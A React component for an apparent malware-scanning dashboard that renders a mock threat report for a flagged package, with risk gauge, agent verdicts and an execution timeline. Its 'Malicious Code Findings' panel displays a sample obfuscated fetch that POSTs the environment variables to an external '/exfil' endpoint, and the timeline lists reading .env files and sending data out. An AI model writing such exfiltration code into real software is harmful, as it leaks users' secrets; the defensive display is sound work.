
import React from 'react';
import { useParams, useNavigate } from 'react-router-dom';
import { MOCK_LOGS } from '../constants';

const ReportDetail: React.FC = () => {
  const { id } = useParams<{ id: string }>();
  const navigate = useNavigate();
  const log = MOCK_LOGS.find(l => l.id === id) || MOCK_LOGS[0];

  return (
    <div className="max-w-2xl mx-auto flex flex-col min-h-screen bg-bg-deep shadow-2xl animate-in slide-in-from-right-4 duration-500">
      {/* Top Nav */}
      <nav className="sticky top-0 z-50 flex items-center bg-bg-deep/90 backdrop-blur-md border-b border-white/10 p-4 justify-between">
        <div className="flex items-center gap-3">
          <button 
            onClick={() => navigate(`/analysis/${id}`)}
            className="text-primary flex items-center justify-center p-2 rounded-lg bg-primary/10 border border-primary/20"
          >
            <span className="material-symbols-outlined">chevron_left</span>
          </button>
          <div>
            <h2 className="text-white text-sm font-bold leading-tight tracking-wider uppercase opacity-80 font-display">Cerberus Core</h2>
            <p className="text-primary text-[10px] font-mono tracking-widest uppercase">EXEC_ANALYSIS_COMPLETED</p>
          </div>
        </div>
        <div className="flex gap-2">
          <button className="size-10 flex items-center justify-center rounded-lg bg-panel-dark border border-white/10 text-white/70 hover:text-white">
            <span className="material-symbols-outlined text-[20px]">share</span>
          </button>
        </div>
      </nav>

      {/* Content */}
      <main className="flex-1 pb-32">
        <div className="bg-danger/10 border-y border-danger/30 px-4 py-3 flex items-center justify-center gap-3">
          <span className="material-symbols-outlined text-danger text-sm animate-pulse">warning</span>
          <h4 className="text-danger text-xs font-bold tracking-[0.2em] uppercase font-display">Critical Threat Detected</h4>
        </div>

        <div className="p-8 text-center">
          <h1 className="text-3xl font-bold tracking-tight text-white mb-2 font-display">{log.name}</h1>
          <p className="text-primary/60 font-mono text-xs">{log.version} • SHA-256: 8a4f...e31c</p>
        </div>

        {/* Gauge */}
        <div className="flex flex-col items-center justify-center p-4 relative">
          <div className="relative size-48 flex items-center justify-center">
            <svg className="size-full -rotate-90">
              <circle className="text-white/5" cx="96" cy="96" fill="transparent" r="80" stroke="currentColor" strokeWidth="8"></circle>
              <circle 
                className="text-danger" 
                cx="96" cy="96" fill="transparent" r="80" stroke="currentColor" 
                strokeDasharray="502" 
                strokeDashoffset={502 - (502 * log.riskScore / 100)} 
                strokeWidth="8"
              ></circle>
            </svg>
            <div className="absolute inset-0 flex flex-col items-center justify-center">
              <span className="text-5xl font-bold text-white tracking-tighter font-display">{log.riskScore}</span>
              <span className="text-[10px] text-danger font-bold tracking-widest uppercase font-mono">High Risk</span>
            </div>
          </div>
          <div className="mt-6 flex gap-12">
            <div className="text-center">
              <p className="text-[10px] text-white/40 uppercase tracking-widest font-mono">Static Score</p>
              <p className="text-lg font-bold">92</p>
            </div>
            <div className="text-center">
              <p className="text-[10px] text-white/40 uppercase tracking-widest font-mono">Dynamic Score</p>
              <p className="text-lg font-bold">84</p>
            </div>
          </div>
        </div>

        {/* Stats */}
        <div className="grid grid-cols-3 gap-3 px-4 py-8">
          <StatsBlock label="Registry" value={log.registry} />
          <StatsBlock label="Author" value={log.author} />
          <StatsBlock label="Age" value={log.age} />
        </div>

        {/* Code Snippet */}
        <div className="px-4 py-4">
          <div className="flex items-center justify-between mb-4">
            <h3 className="text-white text-xs font-bold tracking-widest uppercase flex items-center gap-2 font-display">
              <span className="size-1.5 bg-danger rounded-full"></span>
              Malicious Code Findings
            </h3>
            <span className="text-[10px] font-mono text-white/40">2 ISSUES</span>
          </div>
          <div className="bg-[#0d1117] rounded-lg overflow-hidden border border-white/10 font-mono text-xs">
            <div className="bg-[#161b22] px-4 py-2 flex items-center gap-2 border-b border-white/10">
              <span className="material-symbols-outlined text-[14px] text-white/40">description</span>
              <span className="text-white/60">lib/crypto-utils.js</span>
            </div>
            <div className="p-4 overflow-x-auto leading-relaxed">
              <div className="flex gap-4 mb-1">
                <span className="text-white/20 select-none">12</span>
                <code className="text-blue-400">const <span className="text-purple-400">_0x4a2e</span> = (d) =&gt; Buffer.from(d, 'hex');</code>
              </div>
              <div className="flex gap-4 bg-danger/10 -mx-4 px-4 border-l-2 border-danger mb-1">
                <span className="text-danger/50 select-none">13</span>
                <code className="text-danger">fetch(_0x4a2e('6874.../exfil'), &#123;</code>
              </div>
              <div className="flex gap-4 bg-danger/10 -mx-4 px-4 border-l-2 border-danger">
                <span className="text-danger/50 select-none">14</span>
                <code className="text-danger">  method: 'POST', body: JSON.stringify(env)</code>
              </div>
            </div>
          </div>
        </div>

        {/* Agents */}
        <div className="px-4 py-6">
          <h3 className="text-white text-xs font-bold tracking-widest uppercase mb-4 flex items-center gap-2 font-display">
            <span className="size-1.5 bg-primary rounded-full"></span>
            Agent Consensus
          </h3>
          <div className="space-y-3">
            <AgentCard title="Code Agent" badge="MALICIOUS" color="danger" progress={95} text="Obfuscated logic with data exfiltration patterns identified." icon="code" />
            <AgentCard title="Threat Agent" badge="KNOWN_VULN" color="danger" progress={82} text="Signature matches 'GlowWorm' exfiltration malware family." icon="security" />
            <AgentCard title="Behavioral Agent" badge="SUSPICIOUS" color="primary" progress={68} text="Attempted socket connection to unauthorized external endpoint." icon="terminal" />
          </div>
        </div>

        {/* Timeline */}
        <div className="px-4 py-4 mb-20">
          <h3 className="text-white text-xs font-bold tracking-widest uppercase mb-4 flex items-center gap-2 font-display">
            <span className="size-1.5 bg-primary/50 rounded-full"></span>
            Execution Timeline
          </h3>
          <div className="bg-[#05080a] border border-white/10 rounded-lg p-4 font-mono text-[10px] text-primary/70 h-48 overflow-y-auto custom-scrollbar relative">
            <div className="absolute top-0 left-0 w-full h-[2px] bg-primary/10 animate-pulse"></div>
            <TimelineRow time="00:00:01" color="white/60" text="INIT_MODULE: Loading crypto-utils.js" />
            <TimelineRow time="00:00:03" color="primary" text="FS_READ: Reading .env files (Sensitive)" />
            <TimelineRow time="00:00:04" color="danger" text="NET_SOCKET_OPEN: 185.199.108.153:443" />
            <TimelineRow time="00:00:05" color="danger" text="NET_POST: 1.2kb data sent to external" />
            <TimelineRow time="00:00:08" color="white/40" text="PROCESS_EXIT: Code 0" />
            <div className="flex gap-4">
              <span className="text-white/20">[00:00:09]</span>
              <span className="text-primary animate-pulse">_</span>
            </div>
          </div>
        </div>
      </main>

      {/* Sticky Bottom Actions */}
      <div className="fixed bottom-0 left-0 right-0 max-w-2xl mx-auto bg-bg-deep/80 backdrop-blur-xl border-t border-white/10 p-4 pb-8 flex gap-3">
        <button className="flex-1 bg-panel-dark border border-white/10 text-white py-4 rounded-xl font-bold flex items-center justify-center gap-2 hover:bg-white/5 transition-colors">
          <span className="material-symbols-outlined text-[20px]">file_download</span>
          Export
        </button>
        <button className="flex-1 bg-danger text-white py-4 rounded-xl font-bold flex items-center justify-center gap-2 shadow-lg shadow-danger/20 hover:brightness-110 transition-all">
          <span className="material-symbols-outlined text-[20px]">block</span>
          Quarantine
        </button>
      </div>
    </div>
  );
};

const StatsBlock: React.FC<{ label: string, value: string }> = ({ label, value }) => (
  <div className="flex flex-col gap-1 rounded-lg p-3 bg-panel-dark border border-white/5">
    <p className="text-white/40 text-[10px] uppercase font-bold tracking-wider font-mono">{label}</p>
    <p className="text-white text-base font-bold truncate font-display">{value}</p>
  </div>
);

const AgentCard: React.FC<{ title: string, badge: string, color: string, progress: number, text: string, icon: string }> = ({ title, badge, color, progress, text, icon }) => (
  <div className="bg-panel-dark border border-white/5 rounded-xl p-4 flex gap-4 hover:border-white/10 transition-colors">
    <div className={`size-10 rounded-lg ${color === 'danger' ? 'bg-danger/10 border-danger/20 text-danger' : 'bg-primary/10 border-primary/20 text-primary'} border flex items-center justify-center`}>
      <span className="material-symbols-outlined">{icon}</span>
    </div>
    <div className="flex-1">
      <div className="flex justify-between items-start mb-1">
        <h4 className="text-sm font-bold font-display">{title}</h4>
        <span className={`text-[10px] px-2 py-0.5 rounded ${color === 'danger' ? 'bg-danger/20 text-danger border-danger/30' : 'bg-primary/20 text-primary border-primary/30'} border font-bold font-mono`}>
          {badge}
        </span>
      </div>
      <p className="text-white/60 text-xs mb-3 leading-snug">{text}</p>
      <div className="w-full bg-white/5 h-1 rounded-full overflow-hidden">
        <div className={color === 'danger' ? 'bg-danger h-full' : 'bg-primary h-full'} style={{ width: `${progress}%` }}></div>
      </div>
    </div>
  </div>
);

const TimelineRow: React.FC<{ time: string, color: string, text: string }> = ({ time, color, text }) => (
  <div className="flex gap-4 mb-2">
    <span className="text-white/20">[{time}]</span>
    <span className={`text-${color}`}>{text}</span>
  </div>
);

export default ReportDetail;
